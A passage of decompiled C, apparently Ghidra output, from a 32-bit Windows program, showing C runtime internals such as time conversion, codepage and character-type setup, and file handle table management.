      iVar1 = iVar1 + -6 + (param_5 * 7 - iVar2) + param_6;
    }
    else {
      iVar1 = iVar1 + 1 + (param_5 * 7 - iVar2) + param_6;
    }
    if (param_5 == 5) {
      if ((param_3 & 3) == 0) {
        iVar2 = *(int *)(&DAT_0042c9a0 + param_4 * 4);
      }
      else {
        iVar2 = (&DAT_0042c9d8)[param_4];
      }
      if (iVar2 < iVar1) {
        iVar1 = iVar1 + -7;
      }
    }
  }
  else {
    if ((param_3 & 3) == 0) {
      iVar1 = *(int *)(&DAT_0042c99c + param_4 * 4);
    }
    else {
      iVar1 = *(int *)(&DAT_0042c9d4 + param_4 * 4);
    }
    iVar1 = iVar1 + param_7;
  }
  if (param_1 == 1) {
    DAT_0042bfb4 = iVar1;
    DAT_0042bfb0 = param_3;
    DAT_0042bfb8 = param_11 + (param_10 + (param_9 + param_8 * 0x3c) * 0x3c) * 1000;
    return;
  }
  DAT_0042bfc4 = iVar1;
  DAT_0042bfc8 = param_11 + (param_10 + (param_9 + param_8 * 0x3c) * 0x3c + DAT_0042bf18) * 1000;
  if (DAT_0042bfc8 < 0) {
    DAT_0042bfc0 = param_3;
    DAT_0042bfc8 = DAT_0042bfc8 + 86399999;
    return;
  }
  if (86399999 < DAT_0042bfc8) {
    DAT_0042bfc8 = DAT_0042bfc8 + -86399999;
  }
  DAT_0042bfc0 = param_3;
  return;
}



int * __cdecl FUN_004145c0(int *param_1)

{
  bool bVar1;
  DWORD *pDVar2;
  DWORD DVar3;
  int iVar4;
  int *piVar5;
  int *piVar6;
  undefined4 *puVar7;
  int iVar8;
  int iVar9;
  int iVar10;
  
  bVar1 = false;
  iVar10 = *param_1;
  pDVar2 = FUN_00413de0();
  if (iVar10 < 0) {
    return (int *)0x0;
  }
  if (pDVar2[0x10] == 0) {
    DVar3 = FUN_0040f650(0x24);
    pDVar2[0x10] = DVar3;
    piVar5 = (int *)&DAT_0042d7f8;
    if (DVar3 == 0) goto LAB_004145ff;
  }
  piVar5 = (int *)pDVar2[0x10];
LAB_004145ff:
  iVar8 = iVar10 % 0x7861f80;
  iVar10 = (iVar10 / 0x7861f80) * 4;
  iVar4 = iVar10 + 0x46;
  iVar9 = iVar8;
  if (0x1e1337f < iVar8) {
    iVar9 = iVar8 + -0x1e13380;
    iVar4 = iVar10 + 0x47;
    if (0x1e1337f < iVar9) {
      iVar9 = iVar8 + -0x3c26700;
      iVar4 = iVar10 + 0x48;
      if (iVar9 < 0x1e28500) {
        bVar1 = true;
      }
      else {
        iVar4 = iVar10 + 0x49;
        iVar9 = iVar8 + -0x5a4ec00;
      }
    }
  }
  piVar5[5] = iVar4;
  piVar5[7] = iVar9 / 0x15180;
  puVar7 = (undefined4 *)&DAT_0042c9a0;
  if (!bVar1) {
    puVar7 = &DAT_0042c9d8;
  }
  piVar6 = puVar7 + 1;
  iVar4 = 1;
  iVar10 = *piVar6;
  while (iVar10 < piVar5[7]) {
    piVar6 = piVar6 + 1;
    iVar4 = iVar4 + 1;
    iVar10 = *piVar6;
  }
  piVar5[4] = iVar4 + -1;
  piVar5[3] = piVar5[7] - puVar7[iVar4 + -1];
  iVar10 = *param_1;
  piVar5[8] = 0;
  piVar5[6] = (iVar10 / 0x15180 + 4) % 7;
  piVar5[2] = (iVar9 % 0x15180) / 0xe10;
  iVar10 = (iVar9 % 0x15180) % 0xe10;
  piVar5[1] = iVar10 / 0x3c;
  *piVar5 = iVar10 % 0x3c;
  return piVar5;
}



undefined4 * FUN_00414900(void)

{
  int iVar1;
  undefined4 uVar2;
  int iVar3;
  undefined4 *puVar4;
  
  puVar4 = (undefined4 *)0x0;
  FUN_004119f0(2);
  iVar3 = 0;
  if (0 < DAT_0042fe80) {
    do {
      iVar1 = *(int *)(DAT_0042ee68 + iVar3 * 4);
      if (iVar1 == 0) {
        iVar3 = iVar3 * 4;
        uVar2 = FUN_0040f650(0x38);
        *(undefined4 *)(DAT_0042ee68 + iVar3) = uVar2;
        if (*(int *)(DAT_0042ee68 + iVar3) != 0) {
          InitializeCriticalSection((LPCRITICAL_SECTION)(*(int *)(DAT_0042ee68 + iVar3) + 0x20));
          EnterCriticalSection((LPCRITICAL_SECTION)(*(int *)(DAT_0042ee68 + iVar3) + 0x20));
          puVar4 = *(undefined4 **)(DAT_0042ee68 + iVar3);
        }
        break;
      }
      if ((*(byte *)(iVar1 + 0xc) & 0x83) == 0) {
        FUN_00411ad0(iVar3,iVar1);
        iVar1 = *(int *)(DAT_0042ee68 + iVar3 * 4);
        if ((*(byte *)(iVar1 + 0xc) & 0x83) == 0) {
          puVar4 = *(undefined4 **)(DAT_0042ee68 + iVar3 * 4);
          break;
        }
        FUN_00411b40(iVar3,iVar1);
      }
      iVar3 = iVar3 + 1;
    } while (iVar3 < DAT_0042fe80);
  }
  if (puVar4 != (undefined4 *)0x0) {
    puVar4[1] = 0;
    puVar4[3] = 0;
    puVar4[2] = 0;
    *puVar4 = 0;
    puVar4[7] = 0;
    puVar4[4] = 0xffffffff;
  }
  FUN_00411a70(2);
  return puVar4;
}



BOOL __cdecl
FUN_004149e0(DWORD param_1,LPCWSTR param_2,int param_3,LPWORD param_4,UINT param_5,LCID param_6)

{
  BOOL BVar1;
  int cbMultiByte;
  int *lpMultiByteStr;
  int iVar2;
  LPWORD lpCharType;
  BOOL local_4;
  
  lpCharType = (LPWORD)0x0;
  if (DAT_0042d81c == 0) {
    BVar1 = GetStringTypeW(1,(LPCWSTR)&lpSrcStr_00426298,1,(LPWORD)&local_4);
    if (BVar1 == 0) {
      BVar1 = GetStringTypeA(0,1,(LPCSTR)&lpSrcStr_00426294,1,(LPWORD)&local_4);
      if (BVar1 == 0) {
        return 0;
      }
      DAT_0042d81c = 2;
    }
    else {
      DAT_0042d81c = 1;
    }
  }
  if (DAT_0042d81c != 1) {
    local_4 = DAT_0042d81c;
    if (DAT_0042d81c == 2) {
      local_4 = 0;
      if (param_5 == 0) {
        param_5 = DAT_0042d728;
      }
      cbMultiByte = WideCharToMultiByte(param_5,0x220,param_2,param_3,(LPSTR)0x0,0,(LPCSTR)0x0,
                                        (LPBOOL)0x0);
      if (cbMultiByte == 0) {
        return 0;
      }
      lpMultiByteStr = FUN_00417bb0(1,cbMultiByte);
      if (lpMultiByteStr == (int *)0x0) {
        return 0;
      }
      iVar2 = WideCharToMultiByte(param_5,0x220,param_2,param_3,(LPSTR)lpMultiByteStr,cbMultiByte,
                                  (LPCSTR)0x0,(LPBOOL)0x0);
      if ((iVar2 != 0) &&
         (lpCharType = (LPWORD)FUN_0040f650(cbMultiByte * 2 + 2), lpCharType != (LPWORD)0x0)) {
        if (param_6 == 0) {
          param_6 = DAT_0042d718;
        }
        lpCharType[param_3] = 0xffff;
        lpCharType[param_3 + -1] = 0xffff;
        local_4 = GetStringTypeA(param_6,param_1,(LPCSTR)lpMultiByteStr,cbMultiByte,lpCharType);
        if ((lpCharType[param_3 + -1] == 0xffff) || (lpCharType[param_3] != 0xffff)) {
          local_4 = 0;
        }
        else {
          FUN_00418040((undefined4 *)param_4,(undefined4 *)lpCharType,param_3 * 2);
        }
      }
      FUN_0040f5e0((undefined *)lpMultiByteStr);
      FUN_0040f5e0((undefined *)lpCharType);
    }
    return local_4;
  }
  BVar1 = GetStringTypeW(param_1,param_2,param_3,param_4);
  return BVar1;
}



BOOL __cdecl
FUN_00414b70(DWORD param_1,LPCSTR param_2,int param_3,LPWORD param_4,UINT param_5,LCID param_6,
            int param_7)

{
  BOOL BVar1;
  int iVar2;
  LPCWSTR lpWideCharStr;
  WORD local_2;
  
  lpWideCharStr = (LPCWSTR)0x0;
  if (DAT_0042d820 == 0) {
    BVar1 = GetStringTypeW(1,(LPCWSTR)&lpSrcStr_00426298,1,&local_2);
    if (BVar1 == 0) {
      BVar1 = GetStringTypeA(0,1,(LPCSTR)&lpSrcStr_00426294,1,&local_2);
      if (BVar1 == 0) {
        return 0;
      }
      DAT_0042d820 = 2;
    }
    else {
      DAT_0042d820 = 1;
    }
  }
  if (DAT_0042d820 == 2) {
    if (param_6 == 0) {
      param_6 = DAT_0042d718;
    }
    BVar1 = GetStringTypeA(param_6,param_1,param_2,param_3,param_4);
    return BVar1;
  }
  param_6 = DAT_0042d820;
  if (DAT_0042d820 == 1) {
    param_6 = 0;
    if (param_5 == 0) {
      param_5 = DAT_0042d728;
    }
    iVar2 = MultiByteToWideChar(param_5,(-(uint)(param_7 != 0) & 8) + 1,param_2,param_3,(LPWSTR)0x0,
                                0);
    if (iVar2 != 0) {
      lpWideCharStr = (LPCWSTR)FUN_00417bb0(2,iVar2);
      if (lpWideCharStr != (LPCWSTR)0x0) {
        iVar2 = MultiByteToWideChar(param_5,1,param_2,param_3,lpWideCharStr,iVar2);
        if (iVar2 != 0) {
          BVar1 = GetStringTypeW(param_1,lpWideCharStr,iVar2,param_4);
          FUN_0040f5e0((undefined *)lpWideCharStr);
          return BVar1;
        }
      }
    }
    FUN_0040f5e0((undefined *)lpWideCharStr);
  }
  return param_6;
}



// WARNING: Globals starting with '_' overlap smaller symbols at the same address

undefined4 __cdecl FUN_00414cb0(int param_1)

{
  BYTE *pBVar1;
  byte *pbVar2;
  byte bVar3;
  byte bVar4;
  UINT CodePage;
  UINT *pUVar5;
  BOOL BVar6;
  uint uVar7;
  uint uVar8;
  int iVar9;
  int iVar10;
  BYTE *pBVar11;
  byte *pbVar12;
  byte *pbVar13;
  undefined4 *puVar14;
  _cpinfo local_14;
  
  FUN_004119f0(0x19);
  CodePage = FUN_00414ee0(param_1);
  if (CodePage == DAT_0042da30) {
    FUN_00411a70(0x19);
    return 0;
  }
  if (CodePage == 0) {
    FUN_00414f90();
    FUN_00414fd0();
    FUN_00411a70(0x19);
    return 0;
  }
  iVar10 = 0;
  pUVar5 = &DAT_0042bfd8;
  do {
    if (*pUVar5 == CodePage) {
      puVar14 = &DAT_0042d828;
      for (iVar9 = 0x40; iVar9 != 0; iVar9 = iVar9 + -1) {
        *puVar14 = 0;
        puVar14 = puVar14 + 1;
      }
      *(undefined1 *)puVar14 = 0;
      uVar7 = 0;
      iVar10 = iVar10 * 0x30;
      pbVar12 = (byte *)(iVar10 + 0x42bfe8);
      do {
        bVar3 = *pbVar12;
        for (pbVar13 = pbVar12; (bVar3 != 0 && (bVar3 = pbVar13[1], bVar3 != 0));
            pbVar13 = pbVar13 + 2) {
          uVar8 = (uint)*pbVar13;
          if (uVar8 <= bVar3) {
            bVar4 = (&DAT_0042bfd0)[uVar7];
            do {
              pbVar2 = (byte *)((int)&DAT_0042d828 + uVar8 + 1);
              *pbVar2 = *pbVar2 | bVar4;
              uVar8 = uVar8 + 1;
            } while (uVar8 <= bVar3);
          }
          bVar3 = pbVar13[2];
        }
        uVar7 = uVar7 + 1;
        pbVar12 = pbVar12 + 8;
      } while (uVar7 < 4);
      _DAT_0042ee64 = 1;
      DAT_0042da30 = CodePage;
      DAT_0042da34 = FUN_00414f30(CodePage);
      _DAT_0042da38 = *(undefined4 *)(iVar10 + 0x42bfdc);
      _DAT_0042da3c = *(undefined4 *)(iVar10 + 0x42bfe0);
      _DAT_0042da40 = *(undefined4 *)(iVar10 + 0x42bfe4);
      goto LAB_00414e02;
    }
    pUVar5 = pUVar5 + 0xc;
    iVar10 = iVar10 + 1;
  } while (pUVar5 < &DAT_0042c0c8);
  BVar6 = GetCPInfo(CodePage,&local_14);
  if (BVar6 == 1) {
    puVar14 = &DAT_0042d828;
    for (iVar10 = 0x40; iVar10 != 0; iVar10 = iVar10 + -1) {
      *puVar14 = 0;
      puVar14 = puVar14 + 1;
    }
    *(undefined1 *)puVar14 = 0;
    DAT_0042da34 = 0;
    if (local_14.MaxCharSize < 2) {
      _DAT_0042ee64 = 0;
      DAT_0042da30 = CodePage;
    }
    else {
      DAT_0042da30 = CodePage;
      if (local_14.LeadByte[0] != '\0') {
        pBVar11 = local_14.LeadByte + 1;
        do {
          bVar3 = *pBVar11;
          if (bVar3 == 0) break;
          for (uVar7 = (uint)pBVar11[-1]; uVar7 <= bVar3; uVar7 = uVar7 + 1) {
            *(byte *)((int)&DAT_0042d828 + uVar7 + 1) =
                 *(byte *)((int)&DAT_0042d828 + uVar7 + 1) | 4;
          }
          pBVar1 = pBVar11 + 1;
          pBVar11 = pBVar11 + 2;
        } while (*pBVar1 != 0);
      }
      uVar7 = 1;
      do {
        *(byte *)((int)&DAT_0042d828 + uVar7 + 1) = *(byte *)((int)&DAT_0042d828 + uVar7 + 1) | 8;
        uVar7 = uVar7 + 1;
      } while (uVar7 < 0xff);
      DAT_0042da34 = FUN_00414f30(CodePage);
      _DAT_0042ee64 = 1;
    }
    _DAT_0042da38 = 0;
    _DAT_0042da3c = 0;
    _DAT_0042da40 = 0;
  }
  else {
    if (DAT_0042da44 == 0) {
      FUN_00411a70(0x19);
      return 0xffffffff;
    }
    FUN_00414f90();
  }
LAB_00414e02:
  FUN_00414fd0();
  FUN_00411a70(0x19);
  return 0;
}



int __cdecl FUN_00414ee0(int param_1)

{
  int iVar1;
  bool bVar2;
  
  if (param_1 == -2) {
    DAT_0042da44 = 1;
                    // WARNING: Could not recover jumptable at 0x00414efd. Too many branches
                    // WARNING: Treating indirect jump as call
    iVar1 = GetOEMCP();
    return iVar1;
  }
  if (param_1 == -3) {
    DAT_0042da44 = 1;
                    // WARNING: Could not recover jumptable at 0x00414f12. Too many branches
                    // WARNING: Treating indirect jump as call
    iVar1 = GetACP();
    return iVar1;
  }
  bVar2 = param_1 == -4;
  if (bVar2) {
    param_1 = DAT_0042d728;
  }
  DAT_0042da44 = (uint)bVar2;
  return param_1;
}



undefined4 __cdecl FUN_00414f30(undefined4 param_1)

{
  switch(param_1) {
  case 0x3a4:
    return 0x411;
  default:
    return 0;
  case 0x3a8:
    return 0x804;
  case 0x3b5:
    return 0x412;
  case 0x3b6:
    return 0x404;
  }
}



// WARNING: Globals starting with '_' overlap smaller symbols at the same address

void FUN_00414f90(void)

{
  int iVar1;
  undefined4 *puVar2;
  
  puVar2 = &DAT_0042d828;
  for (iVar1 = 0x40; iVar1 != 0; iVar1 = iVar1 + -1) {
    *puVar2 = 0;
    puVar2 = puVar2 + 1;
  }
  *(undefined1 *)puVar2 = 0;
  DAT_0042da30 = 0;
  _DAT_0042ee64 = 0;
  DAT_0042da34 = 0;
  _DAT_0042da38 = 0;
  _DAT_0042da3c = 0;
  _DAT_0042da40 = 0;
  return;
}



void FUN_00414fd0(void)

{
  BOOL BVar1;
  uint uVar2;
  uint uVar3;
  uint uVar4;
  BYTE *pBVar5;
  ushort *puVar6;
  CHAR *pCVar7;
  _cpinfo local_514;
  CHAR local_500 [256];
  WCHAR local_400 [128];
  WCHAR local_300 [128];
  WORD local_200 [256];
  
  BVar1 = GetCPInfo(DAT_0042da30,&local_514);
  if (BVar1 == 1) {
    uVar2 = 0;
    do {
      local_500[uVar2] = (CHAR)uVar2;
      uVar2 = uVar2 + 1;
    } while (uVar2 < 0x100);
    local_500[0] = ' ';
    if (local_514.LeadByte[0] != 0) {
      pBVar5 = local_514.LeadByte + 1;
      do {
        uVar2 = (uint)local_514.LeadByte[0];
        if (uVar2 <= *pBVar5) {
          uVar3 = (*pBVar5 - uVar2) + 1;
          uVar4 = uVar3 >> 2;
          pCVar7 = local_500 + uVar2;
          while (uVar4 != 0) {
            uVar4 = uVar4 - 1;
            builtin_memcpy(pCVar7,"    ",4);
            pCVar7 = pCVar7 + 4;
          }
          for (uVar3 = uVar3 & 3; uVar3 != 0; uVar3 = uVar3 - 1) {
            *pCVar7 = ' ';
            pCVar7 = pCVar7 + 1;
          }
        }
        local_514.LeadByte[0] = pBVar5[1];
        pBVar5 = pBVar5 + 2;
      } while (local_514.LeadByte[0] != 0);
    }
    FUN_00414b70(1,local_500,0x100,local_200,DAT_0042da30,DAT_0042da34,0);
    FUN_00412fc0(DAT_0042da34,0x100,local_500,(LPCWSTR)0x100,local_400,0x100,DAT_0042da30,0);
    FUN_00412fc0(DAT_0042da34,0x200,local_500,(LPCWSTR)0x100,local_300,0x100,DAT_0042da30,0);
    uVar2 = 0;
    puVar6 = local_200;
    do {
      if ((*puVar6 & 1) == 0) {
        if ((*puVar6 & 2) == 0) {
          (&DAT_0042d930)[uVar2] = 0;
        }
        else {
          *(byte *)((int)&DAT_0042d828 + uVar2 + 1) =
               *(byte *)((int)&DAT_0042d828 + uVar2 + 1) | 0x20;
          (&DAT_0042d930)[uVar2] = *(undefined1 *)((int)local_300 + uVar2);
        }
      }
      else {
        *(byte *)((int)&DAT_0042d828 + uVar2 + 1) = *(byte *)((int)&DAT_0042d828 + uVar2 + 1) | 0x10
        ;
        (&DAT_0042d930)[uVar2] = *(undefined1 *)((int)local_400 + uVar2);
      }
      uVar2 = uVar2 + 1;
      puVar6 = puVar6 + 1;
    } while (uVar2 < 0x100);
    return;
  }
  uVar2 = 0;
  do {
    if ((uVar2 < 0x41) || (0x5a < uVar2)) {
      if ((uVar2 < 0x61) || (0x7a < uVar2)) {
        (&DAT_0042d930)[uVar2] = 0;
      }
      else {
        *(byte *)((int)&DAT_0042d828 + uVar2 + 1) = *(byte *)((int)&DAT_0042d828 + uVar2 + 1) | 0x20
        ;
        (&DAT_0042d930)[uVar2] = (char)uVar2 + -0x20;
      }
    }
    else {
      *(byte *)((int)&DAT_0042d828 + uVar2 + 1) = *(byte *)((int)&DAT_0042d828 + uVar2 + 1) | 0x10;
      (&DAT_0042d930)[uVar2] = (char)uVar2 + ' ';
    }
    uVar2 = uVar2 + 1;
  } while (uVar2 < 0x100);
  return;
}



void FUN_004151b0(void)

{
  FUN_00414cb0(-3);
  return;
}



byte * __cdecl FUN_004151c0(byte *param_1,byte *param_2,uint param_3)

{
  byte bVar1;
  byte bVar2;
  byte *pbVar3;
  uint uVar4;
  uint uVar5;
  byte *pbVar6;
  
  if (DAT_0042da30 == 0) {
    pbVar3 = (byte *)_strncpy((char *)param_1,(char *)param_2,param_3);
    return pbVar3;
  }
  FUN_004119f0(0x19);
  uVar5 = 0;
  pbVar3 = param_1;
  pbVar6 = param_1;
  if (param_3 != 0) {
    do {
      bVar1 = *param_2;
      uVar5 = param_3 - 1;
      bVar2 = *(byte *)((int)&DAT_0042d828 + bVar1 + 1);
      *pbVar6 = bVar1;
      if ((bVar2 & 4) == 0) {
        pbVar3 = pbVar6 + 1;
        param_2 = param_2 + 1;
        if (bVar1 == 0) goto LAB_0041523d;
      }
      else {
        pbVar3 = pbVar6 + 1;
        if (uVar5 == 0) {
          *pbVar6 = 0;
          goto LAB_0041523d;
        }
        bVar1 = param_2[1];
        uVar5 = param_3 - 2;
        *pbVar3 = bVar1;
        pbVar3 = pbVar6 + 2;
        param_2 = param_2 + 2;
        if (bVar1 == 0) {
          *pbVar6 = 0;
          goto LAB_0041523d;
        }
      }
      param_3 = uVar5;
      pbVar6 = pbVar3;
    } while (uVar5 != 0);
    uVar5 = 0;
  }
LAB_0041523d:
  if (uVar5 != 0) {
    for (uVar4 = uVar5 >> 2; uVar4 != 0; uVar4 = uVar4 - 1) {
      pbVar3[0] = 0;
      pbVar3[1] = 0;
      pbVar3[2] = 0;
      pbVar3[3] = 0;
      pbVar3 = pbVar3 + 4;
    }
    for (uVar5 = uVar5 & 3; uVar5 != 0; uVar5 = uVar5 - 1) {
      *pbVar3 = 0;
      pbVar3 = pbVar3 + 1;
    }
  }
  FUN_00411a70(0x19);
  return param_1;
}



byte * __cdecl FUN_00415270(byte *param_1,byte *param_2)

{
  byte *pbVar1;
  
  if (param_2 <= param_1) {
    return (byte *)0x0;
  }
  if (DAT_0042da30 != 0) {
    FUN_004119f0(0x19);
    if ((*(byte *)((int)&DAT_0042d828 + param_2[-1] + 1) & 4) == 0) {
      pbVar1 = param_2 + -2;
      while ((param_1 <= pbVar1 && ((*(byte *)((int)&DAT_0042d828 + *pbVar1 + 1) & 4) != 0))) {
        pbVar1 = pbVar1 + -1;
      }
      FUN_00411a70(0x19);
      return param_2 + (-1 - ((int)param_2 - (int)pbVar1 & 1U));
    }
    FUN_00411a70(0x19);
    return param_2 + -2;
  }
  return param_2 + -1;
}



uint FUN_00415300(void)

{
  undefined4 *puVar1;
  int iVar2;
  int *piVar3;
  uint local_8;
  int local_4;
  
  local_8 = 0xffffffff;
  FUN_004119f0(0x12);
  local_4 = 0;
  iVar2 = 0;
  piVar3 = &DAT_0042ed60;
  do {
    puVar1 = (undefined4 *)*piVar3;
    if (puVar1 == (undefined4 *)0x0) {
      puVar1 = (undefined4 *)FUN_0040f650(0x480);
      if (puVar1 != (undefined4 *)0x0) {
        DAT_0042ee60 = DAT_0042ee60 + 0x20;
        (&DAT_0042ed60)[local_4] = puVar1;
        if (puVar1 < puVar1 + 0x120) {
          do {
            *(undefined1 *)(puVar1 + 1) = 0;
            *puVar1 = 0xffffffff;
            *(undefined1 *)((int)puVar1 + 5) = 10;
            puVar1[2] = 0;
            puVar1 = puVar1 + 9;
          } while (puVar1 < (undefined4 *)((&DAT_0042ed60)[local_4] + 0x480));
        }
        local_8 = local_4 << 5;
        FUN_00415610(local_8);
      }
      break;
    }
    if (puVar1 < puVar1 + 0x120) {
      do {
        if ((*(byte *)(puVar1 + 1) & 1) == 0) {
          if (puVar1[2] == 0) {
            FUN_004119f0(0x11);
            if (puVar1[2] == 0) {
              InitializeCriticalSection((LPCRITICAL_SECTION)(puVar1 + 3));
              puVar1[2] = puVar1[2] + 1;
            }
            FUN_00411a70(0x11);
          }
          EnterCriticalSection((LPCRITICAL_SECTION)(puVar1 + 3));
          if ((*(byte *)(puVar1 + 1) & 1) == 0) {
            *puVar1 = 0xffffffff;
            local_8 = ((int)puVar1 - *piVar3) / 0x24 + iVar2;
            break;
          }
          LeaveCriticalSection((LPCRITICAL_SECTION)(puVar1 + 3));
        }
        puVar1 = puVar1 + 9;
      } while (puVar1 < (undefined4 *)(*piVar3 + 0x480));
    }
    if (local_8 != 0xffffffff) break;
    piVar3 = piVar3 + 1;
    local_4 = local_4 + 1;
    iVar2 = iVar2 + 0x20;
  } while ((int)piVar3 < 0x42ee60);
  FUN_00411a70(0x12);
  return local_8;
}



undefined4 __cdecl FUN_00415470(uint param_1,HANDLE param_2)

{
  DWORD *pDVar1;
  int iVar2;
  
  if (param_1 < DAT_0042ee60) {
    iVar2 = (param_1 & 0x1f) * 0x24;
    if (*(int *)((&DAT_0042ed60)[(int)param_1 >> 5] + iVar2) == -1) {
      if (DAT_004298b4 == 1) {
        if (param_1 == 0) {
          SetStdHandle(0xfffffff6,param_2);
        }
        else {
          if (param_1 == 1) {
            SetStdHandle(0xfffffff5,param_2);
            *(HANDLE *)(DAT_0042ed60 + 0x24) = param_2;
            return 0;
          }
          if (param_1 == 2) {
            SetStdHandle(0xfffffff4,param_2);
            *(HANDLE *)(DAT_0042ed60 + 0x48) = param_2;
            return 0;
          }
        }
      }
      *(HANDLE *)((&DAT_0042ed60)[(int)param_1 >> 5] + iVar2) = param_2;
      return 0;
    }
  }
  pDVar1 = FUN_004137e0();
  *pDVar1 = 9;
  pDVar1 = FUN_004137f0();
  *pDVar1 = 0;
  return 0xffffffff;
}



undefined4 __cdecl FUN_00415520(uint param_1)

{
  int iVar1;
  DWORD *pDVar2;
  int iVar3;
  DWORD nStdHandle;
  
  if (param_1 < DAT_0042ee60) {
    iVar1 = (&DAT_0042ed60)[(int)param_1 >> 5];
    iVar3 = (param_1 & 0x1f) * 0x24;
    if (((*(byte *)(iVar1 + 4 + iVar3) & 1) != 0) && (*(int *)(iVar1 + iVar3) != -1)) {
      if (DAT_004298b4 == 1) {
        if (param_1 == 0) {
          nStdHandle = 0xfffffff6;
        }
        else if (param_1 == 1) {
          nStdHandle = 0xfffffff5;
        }
        else {
          if (param_1 != 2) goto LAB_00415587;
          nStdHandle = 0xfffffff4;
        }
        SetStdHandle(nStdHandle,(HANDLE)0x0);
      }
LAB_00415587:
      *(undefined4 *)((&DAT_0042ed60)[(int)param_1 >> 5] + iVar3) = 0xffffffff;
      return 0;
    }
  }
  pDVar2 = FUN_004137e0();
  *pDVar2 = 9;
  pDVar2 = FUN_004137f0();
  *pDVar2 = 0;
  return 0xffffffff;
}



undefined4 __cdecl FUN_004155c0(uint param_1)

{
  DWORD *pDVar1;
  
  if ((param_1 < DAT_0042ee60) &&
     ((*(byte *)((&DAT_0042ed60)[(int)param_1 >> 5] + 4 + (param_1 & 0x1f) * 0x24) & 1) != 0)) {
    return *(undefined4 *)((&DAT_0042ed60)[(int)param_1 >> 5] + (param_1 & 0x1f) * 0x24);
  }
  pDVar1 = FUN_004137e0();
  *pDVar1 = 9;
  pDVar1 = FUN_004137f0();
  *pDVar1 = 0;
  return 0xffffffff;
}



void __cdecl FUN_00415610(uint param_1)

{
  int iVar1;
  int iVar2;
  
  iVar2 = (param_1 & 0x1f) * 0x24;
  iVar1 = (&DAT_0042ed60)[(int)param_1 >> 5] + iVar2;
  if (*(int *)(iVar1 + 8) == 0) {
    FUN_004119f0(0x11);
    if (*(int *)(iVar1 + 8) == 0) {
      InitializeCriticalSection((LPCRITICAL_SECTION)(iVar1 + 0xc));
      *(int *)(iVar1 + 8) = *(int *)(iVar1 + 8) + 1;
    }
    FUN_00411a70(0x11);
  }
  EnterCriticalSection((LPCRITICAL_SECTION)((&DAT_0042ed60)[(int)param_1 >> 5] + 0xc + iVar2));
  return;
}



void __cdecl FUN_00415680(uint param_1)

{
  LeaveCriticalSection
            ((LPCRITICAL_SECTION)
             ((&DAT_0042ed60)[(int)param_1 >> 5] + 0xc + (param_1 & 0x1f) * 0x24));
  return;
}



void FUN_004156b0(void)

{
  byte bVar1;
  undefined4 *puVar2;
  DWORD DVar3;
  HANDLE hFile;
  byte *pbVar4;
  int iVar5;
  int *piVar6;
  uint uVar7;
  UINT *pUVar8;
  UINT local_48;
  _STARTUPINFOA local_44;
  
  puVar2 = (undefined4 *)FUN_0040f650(0x480);
  if (puVar2 == (undefined4 *)0x0) {
    __amsg_exit(0x1b);
  }
  DAT_0042ee60 = 0x20;
  DAT_0042ed60 = puVar2;
  if (puVar2 < puVar2 + 0x120) {
    do {
      *(undefined1 *)(puVar2 + 1) = 0;
      *puVar2 = 0xffffffff;
      *(undefined1 *)((int)puVar2 + 5) = 10;
      puVar2[2] = 0;
      puVar2 = puVar2 + 9;
    } while (puVar2 < DAT_0042ed60 + 0x120);
  }
  GetStartupInfoA(&local_44);
  if ((local_44.cbReserved2 != 0) && ((UINT *)local_44.lpReserved2 != (UINT *)0x0)) {
    local_48 = *(UINT *)local_44.lpReserved2;
    pUVar8 = (UINT *)((int)local_44.lpReserved2 + 4);
    pbVar4 = (byte *)((int)pUVar8 + local_48);
    if (0x7ff < (int)local_48) {
      local_48 = 0x800;
    }
    if ((int)DAT_0042ee60 < (int)local_48) {
      piVar6 = &DAT_0042ed64;
      do {
        puVar2 = (undefined4 *)FUN_0040f650(0x480);
        if (puVar2 == (undefined4 *)0x0) {
          local_48 = DAT_0042ee60;
          break;
        }
        *piVar6 = (int)puVar2;
        DAT_0042ee60 = DAT_0042ee60 + 0x20;
        if (puVar2 < puVar2 + 0x120) {
          do {
            *(undefined1 *)(puVar2 + 1) = 0;
            *puVar2 = 0xffffffff;
            *(undefined1 *)((int)puVar2 + 5) = 10;
            puVar2[2] = 0;
            puVar2 = puVar2 + 9;
          } while (puVar2 < (undefined4 *)(*piVar6 + 0x480));
        }
        piVar6 = piVar6 + 1;
      } while ((int)DAT_0042ee60 < (int)local_48);
    }
    uVar7 = 0;
    if (0 < (int)local_48) {
      do {
        if (((*(HANDLE *)pbVar4 != (HANDLE)0xffffffff) && ((*pUVar8 & 1) != 0)) &&
           (((*pUVar8 & 8) != 0 || (DVar3 = GetFileType(*(HANDLE *)pbVar4), DVar3 != 0)))) {
          puVar2 = (undefined4 *)((int)(&DAT_0042ed60)[(int)uVar7 >> 5] + (uVar7 & 0x1f) * 0x24);
          *puVar2 = *(undefined4 *)pbVar4;
          *(byte *)(puVar2 + 1) = (byte)*pUVar8;
        }
        uVar7 = uVar7 + 1;
        pUVar8 = (UINT *)((int)pUVar8 + 1);
        pbVar4 = pbVar4 + 4;
      } while ((int)uVar7 < (int)local_48);
    }
  }
  iVar5 = 0;
  do {
    puVar2 = DAT_0042ed60 + iVar5 * 9;
    if (DAT_0042ed60[iVar5 * 9] == -1) {
      *(undefined1 *)(puVar2 + 1) = 0x81;
      if (iVar5 == 0) {
        DVar3 = 0xfffffff6;
      }
      else {
        DVar3 = 0xfffffff5 - (iVar5 != 1);
      }
      hFile = GetStdHandle(DVar3);
      if ((hFile == (HANDLE)0xffffffff) || (DVar3 = GetFileType(hFile), DVar3 == 0)) {
        bVar1 = *(byte *)(puVar2 + 1) | 0x40;
        goto LAB_0041589e;
      }
      *puVar2 = hFile;
      if ((DVar3 & 0xff) == 2) {
        bVar1 = *(byte *)(puVar2 + 1) | 0x40;
        goto LAB_0041589e;
      }
      if ((DVar3 & 0xff) == 3) {
        bVar1 = *(byte *)(puVar2 + 1) | 8;
        goto LAB_0041589e;
      }
    }
    else {
      bVar1 = *(byte *)(puVar2 + 1) | 0x80;
LAB_0041589e:
      *(byte *)(puVar2 + 1) = bVar1;
    }
    iVar5 = iVar5 + 1;
    if (2 < iVar5) {
      SetHandleCount(DAT_0042ee60);
      return;
    }
  } while( true );
}



int FUN_004158c0(void)

{
  DWORD DVar1;
  DWORD DVar2;
  uint uVar3;
  int iVar4;
  DWORD *pDVar5;
  HANDLE hFile;
  BOOL BVar6;
  int iVar7;
  int iVar8;
  uint uVar9;
  undefined4 *puVar10;
  uint in_stack_00001008;
  int in_stack_0000100c;
  
  FUN_0040ff40();
  iVar8 = 0;
  DVar1 = FUN_00413880(in_stack_00001008,0,1);
